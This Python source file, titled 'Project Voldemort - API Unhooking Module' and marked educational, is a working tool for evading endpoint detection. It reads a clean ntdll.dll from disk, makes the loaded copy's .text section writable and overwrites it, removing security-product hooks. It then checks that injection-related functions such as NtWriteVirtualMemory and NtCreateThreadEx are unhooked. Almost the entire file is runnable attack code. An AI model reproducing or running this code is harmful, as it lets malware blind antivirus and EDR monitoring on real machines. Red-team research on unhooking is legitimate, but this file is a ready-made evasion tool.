"""
Project Voldemort - API Unhooking Module
=========================================
Demonstrates detection and removal of EDR hooks from ntdll.dll.
Reads a clean copy of ntdll from disk and restores hooked functions.

EDUCATIONAL USE ONLY
"""

import ctypes
import os
from ctypes import wintypes

# ==================== CONSTANTS ====================
PAGE_EXECUTE_READWRITE = 0x40
PAGE_EXECUTE_READ = 0x20
MEM_COMMIT = 0x1000

# ==================== NTDLL UNHOOKING ====================
class NtdllUnhooker:
    """
    Removes EDR hooks from ntdll.dll by overwriting hooked bytes
    with clean bytes read directly from the ntdll.dll file on disk.
    """
    
    def __init__(self):
        self.ntdll_path = os.path.join(os.environ['SYSTEMROOT'], 'System32', 'ntdll.dll')
        self.clean_ntdll = None
        self.ntdll_base = None
        self.ntdll_size = None
    
    def get_module_info(self):
        """Get the base address and size of ntdll.dll in memory"""
        kernel32 = ctypes.windll.kernel32
        
        # Get handle to ntdll
        h_ntdll = kernel32.GetModuleHandleW("ntdll.dll")
        if not h_ntdll:
            print("[-] Failed to get ntdll handle")
            return False
        
        self.ntdll_base = h_ntdll
        
        # Get module info for size
        class MODULEINFO(ctypes.Structure):
            _fields_ = [
                ("lpBaseOfDll", ctypes.c_void_p),
                ("SizeOfImage", wintypes.DWORD),
                ("EntryPoint", ctypes.c_void_p)
            ]
        
        psapi = ctypes.windll.psapi
        mi = MODULEINFO()
        h_process = kernel32.GetCurrentProcess()
        
        if psapi.GetModuleInformation(h_process, h_ntdll, ctypes.byref(mi), ctypes.sizeof(mi)):
            self.ntdll_size = mi.SizeOfImage
            print(f"[+] ntdll.dll Base: {hex(self.ntdll_base)}")
            print(f"[+] ntdll.dll Size: {self.ntdll_size} bytes")
            return True
        
        return False
    
    def read_clean_ntdll(self):
        """Read the clean ntdll.dll from disk"""
        try:
            with open(self.ntdll_path, 'rb') as f:
                self.clean_ntdll = f.read()
            print(f"[+] Read clean ntdll from: {self.ntdll_path}")
            print(f"[+] Clean ntdll size: {len(self.clean_ntdll)} bytes")
            return True
        except Exception as e:
            print(f"[-] Failed to read ntdll: {e}")
            return False
    
    def parse_pe_sections(self, pe_data):
        """Parse PE headers to find .text section"""
        # DOS Header
        if pe_data[0:2] != b'MZ':
            return None
        
        e_lfanew = ctypes.c_uint32.from_buffer_copy(pe_data[0x3C:0x40]).value
        
        # PE Signature
        if pe_data[e_lfanew:e_lfanew+4] != b'PE\x00\x00':
            return None
        
        # COFF Header
        coff_offset = e_lfanew + 4
        num_sections = ctypes.c_uint16.from_buffer_copy(pe_data[coff_offset+2:coff_offset+4]).value
        optional_header_size = ctypes.c_uint16.from_buffer_copy(pe_data[coff_offset+16:coff_offset+18]).value
        
        # Section Headers start
        section_offset = coff_offset + 20 + optional_header_size
        
        sections = []
        for i in range(num_sections):
            sec_start = section_offset + (i * 40)
            name = pe_data[sec_start:sec_start+8].rstrip(b'\x00').decode('ascii', errors='ignore')
            virtual_size = ctypes.c_uint32.from_buffer_copy(pe_data[sec_start+8:sec_start+12]).value
            virtual_addr = ctypes.c_uint32.from_buffer_copy(pe_data[sec_start+12:sec_start+16]).value
            raw_size = ctypes.c_uint32.from_buffer_copy(pe_data[sec_start+16:sec_start+20]).value
            raw_addr = ctypes.c_uint32.from_buffer_copy(pe_data[sec_start+20:sec_start+24]).value
            
            sections.append({
                'name': name,
                'virtual_size': virtual_size,
                'virtual_addr': virtual_addr,
                'raw_size': raw_size,
                'raw_addr': raw_addr
            })
        
        return sections
    
    def unhook_text_section(self):
        """
        Overwrite the .text section of ntdll in memory with clean bytes from disk.
        This removes any hooks placed by EDR/AV.
        """
        kernel32 = ctypes.windll.kernel32
        
        # Parse sections from clean ntdll
        sections = self.parse_pe_sections(self.clean_ntdll)
        if not sections:
            print("[-] Failed to parse PE sections")
            return False
        
        text_section = None
        for sec in sections:
            if sec['name'] == '.text':
                text_section = sec
                break
        
        if not text_section:
            print("[-] .text section not found")
            return False
        
        print(f"[*] .text section: VirtualAddr={hex(text_section['virtual_addr'])}, Size={text_section['virtual_size']}")
        
        # Get clean .text bytes
        clean_text = self.clean_ntdll[text_section['raw_addr']:text_section['raw_addr'] + text_section['raw_size']]
        
        # Calculate address in memory
        text_addr = self.ntdll_base + text_section['virtual_addr']
        
        # Change memory protection to RWX
        old_protect = wintypes.DWORD()
        if not kernel32.VirtualProtect(
            ctypes.c_void_p(text_addr),
            text_section['virtual_size'],
            PAGE_EXECUTE_READWRITE,
            ctypes.byref(old_protect)
        ):
            print(f"[-] VirtualProtect failed: {kernel32.GetLastError()}")
            return False
        
        # Overwrite with clean bytes
        ctypes.memmove(text_addr, clean_text, len(clean_text))
        print(f"[+] Restored {len(clean_text)} bytes to .text section")
        
        # Restore original protection
        kernel32.VirtualProtect(
            ctypes.c_void_p(text_addr),
            text_section['virtual_size'],
            old_protect.value,
            ctypes.byref(old_protect)
        )
        
        return True
    
    def run(self):
        """Execute the full unhooking process"""
        print("=" * 50)
        print("  API Unhooking - Removing EDR Hooks")
        print("=" * 50 + "\n")
        
        if not self.get_module_info():
            return False
        
        if not self.read_clean_ntdll():
            return False
        
        if not self.unhook_text_section():
            return False
        
        print("\n[+] Unhooking Complete! EDR hooks should be removed.")
        return True


# ==================== VERIFICATION ====================
def verify_unhook(function_name):
    """Check if a function is still hooked after unhooking"""
    try:
        ntdll = ctypes.windll.ntdll
        func_addr = ctypes.cast(getattr(ntdll, function_name), ctypes.c_void_p).value
        
        first_bytes = (ctypes.c_ubyte * 5)()
        ctypes.memmove(first_bytes, func_addr, 5)
        
        # Check for JMP hook
        if first_bytes[0] in [0xE9, 0xFF, 0xEB]:
            return False, "HOOKED"
        
        # Should start with: mov r10, rcx (4C 8B D1)
        if first_bytes[0] == 0x4C and first_bytes[1] == 0x8B and first_bytes[2] == 0xD1:
            return True, "CLEAN"
        
        return True, "UNKNOWN"
    except:
        return False, "ERROR"


# ==================== MAIN ====================
if __name__ == "__main__":
    print("\n[*] Project Voldemort - API Unhooking Module\n")
    
    # Check functions before unhooking
    test_functions = ["NtAllocateVirtualMemory", "NtWriteVirtualMemory", "NtCreateThreadEx"]
    
    print("[*] Checking hooks BEFORE unhooking:")
    for func in test_functions:
        status, msg = verify_unhook(func)
        print(f"    {func}: {msg}")
    
    # Run unhooker
    unhooker = NtdllUnhooker()
    unhooker.run()
    
    # Check functions after unhooking
    print("\n[*] Checking hooks AFTER unhooking:")
    for func in test_functions:
        status, msg = verify_unhook(func)
        print(f"    {func}: {msg}")
